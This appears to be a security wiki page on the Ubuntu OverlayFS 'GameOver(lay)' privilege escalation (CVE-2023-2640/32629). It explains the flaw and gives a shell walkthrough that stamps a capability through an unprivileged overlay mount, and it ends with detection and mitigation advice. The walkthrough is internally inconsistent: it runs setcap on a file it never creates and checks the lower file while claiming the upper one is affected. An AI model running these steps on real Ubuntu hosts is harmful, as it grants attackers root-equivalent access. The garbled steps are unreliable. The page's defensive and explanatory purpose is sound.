# OverlayFS GameOverlay privesc (CVE-2023-2640 / CVE-2023-32629)

> Ubuntu's downstream OverlayFS lets an unprivileged user namespace stamp `security.capability` on a file that copy-up then propagates "unscoped" onto the real upper filesystem, where executing it grants root-equivalent capabilities.

## Mechanism

!!! note
    Setting the `security.capability` xattr is only safe when validated against the namespace
    that owns the underlying superblock (`cap_convert_nscap()`, added upstream Dec 2020). Ubuntu
    carries a 2018 OverlayFS change that writes xattrs during copy-up via
    `__vfs_setxattr_noperm()` — a path that **bypasses** the permission/`cap_convert_nscap`
    check that `vfs_setxattr()` enforces. So when overlayfs copies a lower file up,
    `ovl_copy_xattr` -> `ovl_do_setxattr` re-writes the capability blob onto the upper inode
    **without** re-scoping it to the current (attacker) user namespace.

The breaking invariant: a file capability set under a weak, namespaced check must not be
honored as a full capability on the host filesystem. Ubuntu's `noperm` copy-up path persists it
unscoped, so the bit is honored at exec time outside the namespace — yielding root-equivalent
privilege. CVE-2023-32629 is the sibling flow through `ovl_copy_up_meta_inode_data()` when
`metacopy=on`, where the same skipped check applies to a metadata-only copy-up.

## Walkthrough

An unprivileged user creates a user+mount namespace (Ubuntu allows unprivileged overlay
mounts), sets the capability inside, then triggers copy-up:

```sh
# enter user+mount ns mapped to uid 0 inside
unshare -rm bash

mkdir lower upper workdir mount
# stamp the lower file with a capability we want to land on the host
setcap cap_sys_admin+eip lower/suid

mount -t overlay overlay \
    -o rw,lowerdir=lower,upperdir=upper,workdir=workdir mount

# touching the file in the merged dir forces a copy-up into upper/
touch mount/suid

# the capability survived copy-up, unscoped, on the real upper file
getcap lower/suid
```

Outside the namespace, `upper/suid` now carries `cap_sys_admin` (or another chosen capability)
that the host kernel honors at exec, giving an attacker root-equivalent power.

??? example "Expected getcap output"
    ```
    lower/suid cap_sys_admin=eip
    ```
    The same capability is now present on the copied-up `upper/suid`, where it is honored
    outside the user namespace.

!!! warning
    This is **Ubuntu-specific** (and downstreams like some Kali builds) — mainline OverlayFS
    does not take the `__vfs_setxattr_noperm` shortcut, so stock upstream kernels are not
    affected by these two CVE IDs. Vulnerable Ubuntu kernels include 6.2.0 (23.04 / 22.04),
    5.19.0 (22.10 / 22.04); 5.15.0 on 22.04 is not affected by CVE-2023-2640. Patched in Ubuntu
    kernels released 2023-07-24.

## Detection

An unprivileged `mount -t overlay` from inside a user namespace, immediately followed by a
`security.capability` xattr write on a copy-up'd file, is a strong signal. Watch `setcap`/
`setxattr` on overlay upperdirs and `unshare(CLONE_NEWUSER)` by non-root.

## Mitigation

- Apply Ubuntu's 2023-07 kernel updates (re-route copy-up xattr writes through the checked
  path).
- Disable unprivileged user namespaces: `sysctl -w kernel.unprivileged_userns_clone=0` removes
  the unprivileged overlay-mount path entirely.

See also [OverlayFS metadata copy-up privesc (CVE-2023-0386)](overlayfs-metadata-copy-up-privesc.md)
and [OverlayFS userns capability privesc](overlayfs-userns-capability-privesc.md).

## References

- [GameOver(lay): Ubuntu OverlayFS vulnerability (Wiz)](https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability)
- [GameOver(lay) PoC and details (gist, win3zz)](https://gist.github.com/win3zz/aa1ac16c4458aaaec6dd79343b8cd46f)
- [GameOver(lay) LPE in Ubuntu kernel (ProjectDiscovery)](https://projectdiscovery.io/blog/gameover-lay-local-privilege-escalation-in-ubuntu-kernel)
